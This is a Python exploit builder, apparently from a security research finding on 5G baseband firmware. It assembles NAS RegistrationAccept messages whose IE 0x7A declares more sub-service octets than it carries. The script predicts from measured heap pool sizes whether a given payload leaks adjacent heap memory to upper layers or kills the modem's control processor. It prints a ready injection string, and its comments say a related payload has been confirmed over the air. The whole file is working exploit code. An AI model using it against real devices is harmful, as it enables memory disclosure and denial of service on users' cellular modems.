#!/usr/bin/env python3
"""12_mkleak_hex.py -- build a finding-12 QCORE_NAS_INJECT_HEXES word for any (P, L).

    12_mkleak_hex.py <P> <L> [filler_hex_byte] [--minimal]

P = sub-services octets ACTUALLY SUPPLIED, L = sub-services length DECLARED.
The defect is that the firmware validates L only against the destination field size
(0 < L < 0x82) and never against the octets remaining in the received IE.

Predicted outcome, from the MEASURED pool ladder (payload 16 / 40 / 68 / 116; the source
pointer sits 7 octets into the block, so available = payload - 7):

    L <= available  ->  no assert, (L - P) octets of adjacent heap forwarded to L4
    L >  available  ->  osa_threadx_buff_mgr.c:1035, CP dead

This script prints both the word and that prediction, so a run can be scored before it is
flown.  The ladder is a property of the running heap, not of the image: treat the
prediction as a strong prior, not a guarantee.
"""
import sys

# RegistrationAccept up to (but excluding) IE 0x7A -- the IE set of the 4/4 OTA-confirmed
# payload, so only the 0x7A changes between runs.
RA_FULL = ("7e0042010177000bf200f130aaffff0000aaaa"      # hdr + reg result + 5G-GUTI
           "54074000f130000001"                          # TAI list
           "15020101"                                    # allowed NSSAI
           "210101"                                      # 5GS network feature support
           "50020000")                                   # PDU session status
# No optional IE except 0x7A.  Carries no 5G-GUTI, so it does not poison the UE -- but a
# RegistrationAccept with no GUTI has NOT been verified over the air.
RA_MIN = "7e00420101"
SMC = "7e005d020002f0f0e1360102"

# MEASURED: N -> pool payload.  N = IE content length - 1.
LADDER = [(12, 16), (36, 40), (64, 68), (112, 116)]


def predict(P):
    """-> (N, payload, available) or (N, None, None) past the measured ladder."""
    N = 3 + P
    for n_max, payload in LADDER:
        if N <= n_max:
            return N, payload, payload - 7
    return N, None, None


def build(P, L, filler="aa", minimal=False):
    if not (0 < L < 0x82):
        raise SystemExit("L must satisfy 0 < L < 0x82 (130); the firmware skips the copy "
                         "outside that range and nothing happens at all")
    val = "570138" + "%02x" % L + filler * P
    ie = "7a%04x%s" % (len(val) // 2, val)
    return (RA_MIN if minimal else RA_FULL) + ie


def main():
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    minimal = "--minimal" in sys.argv
    if len(args) < 2:
        raise SystemExit(__doc__)
    P, L = int(args[0]), int(args[1])
    filler = args[2] if len(args) > 2 else "aa"
    if len(filler) != 2:
        raise SystemExit("filler must be one hex byte, e.g. aa or 41")

    ra = build(P, L, filler, minimal)
    N, payload, avail = predict(P)

    print("P (supplied)       = %d" % P)
    print("L (declared)       = %d (0x%02x)" % (L, L))
    print("IE 0x7A content    = %d octets  (RegistrationAccept = %d octets)"
          % (4 + P, len(ra) // 2))
    print("N (alloc request)  = %d" % N)
    if payload is None:
        print("pool payload       = UNKNOWN (past the measured ladder 16/40/68/116)")
        print("PREDICTION         = none -- run the boundary by bisection")
    else:
        print("pool payload       = %d  (measured)" % payload)
        print("available          = %d" % avail)
        if L > avail:
            print("PREDICTION         = ASSERT osa_threadx_buff_mgr.c:1035, CP DEAD "
                  "(reads %d octet(s) past the block end)" % (L - avail))
        else:
            print("PREDICTION         = SURVIVES, %d octet(s) of adjacent heap forwarded "
                  "to L4" % max(0, L - P))
    print()
    print("QCORE_NAS_INJECT_HEXES=%s" % ",".join([SMC, ra, SMC]))


if __name__ == "__main__":
    main()
